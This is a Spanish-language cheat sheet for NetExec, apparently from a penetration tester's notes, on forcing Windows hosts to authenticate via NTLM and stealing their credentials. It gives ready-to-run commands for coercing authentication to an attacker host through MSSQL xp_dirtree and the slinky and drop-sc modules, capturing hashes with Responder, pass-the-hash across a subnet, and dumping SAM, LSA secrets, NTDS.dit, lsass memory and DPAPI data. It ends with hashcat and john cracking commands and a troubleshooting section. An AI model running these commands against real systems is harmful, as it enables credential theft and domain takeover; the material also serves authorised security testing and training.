---
tags:
  - windows
  - active-directory
  - netexec
  - ntlm
  - hash-capture
  - responder
  - relay
  - credenciales
---
## Uso

NetExec puede ser usado para forzar a sistemas remotos a autenticarse contra un servidor controlado por el atacante, capturando así hashes NTLMv1/NTLMv2. Esto se logra mediante técnicas como `xp_dirtree` en MSSQL, rutas UNC, o módulos específicos. Los hashes capturados pueden crackearse offline o usarse en ataques NTLM relay.

Casos de uso principales:
- Forzar autenticación NTLM desde servicios remotos (MSSQL, SMB)
- Capturar NTLMv2 para cracking offline con hashcat/john
- Combinar con Responder para captura de hashes en red
- Pass-the-Hash con hashes obtenidos de volcado de memoria

---

## Cheat Sheet

```bash
# --- Captura de hash via MSSQL xp_dirtree ---
# 1. Iniciar Responder en el atacante
sudo responder -I eth0 -wv

# 2. Forzar autenticación NTLM desde MSSQL
nxc mssql <IP> -u <u> -p <p> -d <dom> -q "EXEC master..xp_dirtree '\\\\<ATTACKER_IP>\\share'"

# --- Captura de hash via SMB con módulo ---
# Módulo para forzar autenticación NTLM
nxc smb <IP> -u <u> -p <p> -M slinky -o SERVER=<ATTACKER_IP> NAME=test
nxc smb <IP> -u <u> -p <p> -M drop-sc -o URL=\\\\<ATTACKER_IP>\\share

# --- Pass the Hash (PTH) ---
# Autenticarse con hash NTLM en lugar de contraseña
nxc smb <IP> -u <user> -H <NTLM_hash>
nxc smb <IP> -u <user> -H <LM_hash>:<NT_hash>
nxc smb <IP> -u Administrator -H aad3b435b51404eeaad3b435b51404ee:32ed87bdb5fdc5e9cba88547376818d4

# PTH a múltiples hosts
nxc smb <IP>/24 -u Administrator -H <NT_hash> --local-auth

# --- Dump de hashes con credenciales de admin ---
# SAM database (hashes locales)
nxc smb <IP> -u <u> -p <p> --sam

# LSA secrets
nxc smb <IP> -u <u> -p <p> --lsa

# NTDS.dit (hashes de dominio, solo en DC)
nxc smb <IP> -u <u> -p <p> --ntds
nxc smb <IP> -u <u> -p <p> --ntds --users <user>  # usuario específico

# Dump con módulo lsassy (in-memory)
nxc smb <IP> -u <u> -p <p> -M lsassy

# Dump DPAPI
nxc smb <IP> -u <u> -p <p> -M dpapi

# --- Cracking de NTLMv2 capturado ---
hashcat -m 5600 hashes_ntlmv2.txt /usr/share/wordlists/rockyou.txt
john --wordlist=rockyou.txt --format=netntlmv2 hashes_ntlmv2.txt

# --- Cracking de NT hash (del SAM/NTDS) ---
hashcat -m 1000 nt_hashes.txt rockyou.txt
```

Tipos de hash y sus modos:
| Tipo | Modo Hashcat | Fuente |
|---|---|---|
| NT Hash | 1000 | SAM, NTDS, lsassy |
| NTLMv1 | 5500 | Captura de red |
| NTLMv2 | 5600 | Captura de red / Responder |
| NetNTLMv2 | 5600 | Igual que NTLMv2 |

---

## Troubleshooting

**Responder no captura hashes**
- Verificar que la interfaz es correcta: `sudo responder -I eth0`
- Responder y Metasploit/otros no pueden compartir el puerto 445 simultáneamente
- En algunas redes el tráfico SMB va a IPs específicas; usar `--lm` o `--disable-ess` si es v1

**`xp_dirtree` no genera autenticación NTLM**
- Verificar que `xp_dirtree` está disponible: `nxc mssql <IP> -u <u> -p <p> -q "EXEC xp_dirtree 'C:\\''"`
- Puede estar bloqueado por firewall saliente en el servidor MSSQL
- Alternativamente intentar: `EXEC xp_fileexist '\\<IP>\share'`

**Pass-the-Hash falla con `STATUS_LOGON_FAILURE`**
- En Windows 10/11 y Server 2019+, PTH para cuentas locales requiere `LocalAccountTokenFilterPolicy=1`
- PTH funciona directamente para cuentas de dominio
- Verificar que el hash es NT (segunda parte después de `:`): solo se usa el NT hash

**`--ntds` tarda mucho o falla**
- NTDS puede ser varios GB en entornos grandes; usar `--ntds --users <user>` para usuarios específicos
- Usar el método VSS: `nxc smb <IP> -u <u> -p <p> --ntds vss`
- Asegurarse de tener `Pwn3d!` (admin real) para dump de NTDS

**Hashes del SAM son LM:NT y el LM es `aad3b435...`**
- El LM hash vacío (`aad3b435b51404eeaad3b435b51404ee`) indica que LM está deshabilitado (normal)
- Solo usar la parte NT para PTH y cracking (modo 1000)
